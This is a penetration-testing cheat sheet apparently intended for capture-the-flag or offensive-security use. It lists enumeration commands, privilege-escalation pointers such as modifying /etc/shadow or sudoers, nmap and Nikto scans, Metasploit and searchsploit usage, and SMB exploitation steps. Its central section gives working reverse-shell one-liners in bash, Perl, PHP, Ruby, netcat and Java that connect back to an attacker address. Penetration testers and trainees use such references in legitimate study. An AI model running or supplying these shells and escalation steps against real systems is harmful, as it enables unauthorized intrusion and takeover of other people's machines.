__Local Enumeration on Target Machine__
```
php -v » PHP version
Python -V » Python version
Perl -v » Perl version
ls /usr/bin » contents of /usr/bin
uname -a » System information on Linux
dir C:\"Program Files"  » Directory contents Windows Program Files folder 
systeminfo » System info on Windows
id » Current user Linux
whoami » Current user Windows
pwd » Print Working Directory
```
* LinEnum script
* Look for world writable scripts, directories, chron jobs, SUID files you can modify,
* Try to modify etc/shadow or etc/sudoers
* Good sudo commands
```
sudo -l » All the sudo commands the current user can run 
sudo su - » Switch user to root
sudo vi » open any file as root
sudo nano » open any file as root
```

__Scripts to find world writable directories/files__
* World writable directories:
```
find / \( -wholename '/home/homedir*' -prune \) -o \( -type d -perm -0002 \) -exec ls -ld '{}' ';' 2>/dev/null | grep -v root
```
* World writable directories for root:
```
find / \( -wholename ‘/home/homedir*’ -prune \) -o \( -type d -perm -0002 \) -exec ls -ld ‘{}’ ‘;’ 2>/dev/null | grep root
```
* World writable files:
```
find / \( -wholename ‘/home/homedir/*’ -prune -o -wholename ‘/proc/*’ -prune \) -o \( -type f -perm -0002 \) -exec ls -l ‘{}’ ‘;’ 2>/dev/null
```
* Find world writable files in /etc:
```
find /etc -perm -2 -type f 2>/dev/null
```
* And the following command searches for world writable directories:
```
find / -writable -type d 2>/dev/null
```

__Web Servers__
* Nikto » Web Server assessment tool to locate vulnerabilities. 
```
nikto -h [target ip][optional: port] » Default is port 80
```


__Reverse Shells__
* bash
``` 
bash -i >& /dev/tcp/[attacker IP]/[attacker LPORT] 0>&1 
```
* Perl
```
perl -e 'use Socket;$i="10.0.0.1";$p=1234;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'
```
* PHP
```
php -r '$sock=fsockopen("10.0.0.1",1234);exec("/bin/sh -i <&3 >&3 2>&3");'
```
* Ruby
```
ruby -rsocket -e'f=TCPSocket.open("10.0.0.1",1234).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'
```
* Netcat
```
nc -e /bin/sh 10.0.0.1 1234
```
or
```
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.0.0.1 1234 >/tmp/f
```
* Java
```
r = Runtime.getRuntime()
p = r.exec(["/bin/bash","-c","exec 5<>/dev/tcp/10.0.0.1/2002;cat <&5 | while read line; do \$line 2>&5 >&5; done"] as String[])
p.waitFor()
```
__Metasploit search tips__
* "search help"
* Can use keywords. Ex: "search type:exploits"
* search the metasploit db for exploits. Can be narrowed down to the specific system you are trying to compromise. After an exploit is chosen, choose the appropriate payload. The best option is to establish a reverse shell. If using an exploit not on Metasploit, you need to set up a multi handler to listen for the response (metasploit automatically does this) Order of recommended payloads is:
  * windows/meterpreter/reverse_tcp
  * java/meterpreter/reverse_tcp
  * php/meterpreter/reverse_tcp
  * php/meterpreter_reverse_tcp
  * ruby/shell_reverse_tcp
  * cmd/unix/interact
  * cmd/unix/reverse
  * cmd/unix/reverse_perl
  * cmd/unix/reverse_netcat_gaping
  * windows/meterpreter/reverse_nonx_tcp
  * windows/meterpreter/reverse_ord_tcp
  * windows/shell/reverse_tcp
  * generic/shell_reverse_tcp  
* There are 4 categories of programs to choose from:
  * Auxilary: Good for scanning (probably correct)
  * Exploits: Specific exploits for systems
  * Payloads: Payload attached to exploit
  * Post: Programs to use after establishing shell

__Exploit-db__
* searchploit » Show options
* searchsploit -u » update database
* searchploit [term]


__Meterpreter__
* type "shell" to drop to native shell

__nmap__  - used for host discovery on local network
```
nmap  -sn [ip network] » Host discovery ping scan
nmap -sT [target host] » TCP connect scan
nmap -sS [target host] » TCP SYN scan
nmap -sU [target host] » UDP port scan
nmap -sV [target IP address] » port scan with service detection
nmap -sV -O [target IP address] » port scan with service and OS detection
nmap -A [target IP address] » aggressive scan
nmap -p 1-100 [target host] » scanning port ranges
nmap -sU -sS -p U:137-139,T:137-139,445 [target host] 
nmap --script=[scriptname] [target host] » executes scripts
nmap -vv -Pn --script [key words] [target ip] - scans target for vulnerabilities based on key words
```
__For SMB exploits (ports 135, 139, 445):__
*  enum4linux [target host] » Enumeration
*  nmap -vv -Pn --script smb-vuln* [target ip] » returns known vulnerabilities with system
*  Search metasploit for scripts for those vulnerabilities
*  Add payloads » use show payloads in metasploit, reverse tcp shell is most reliable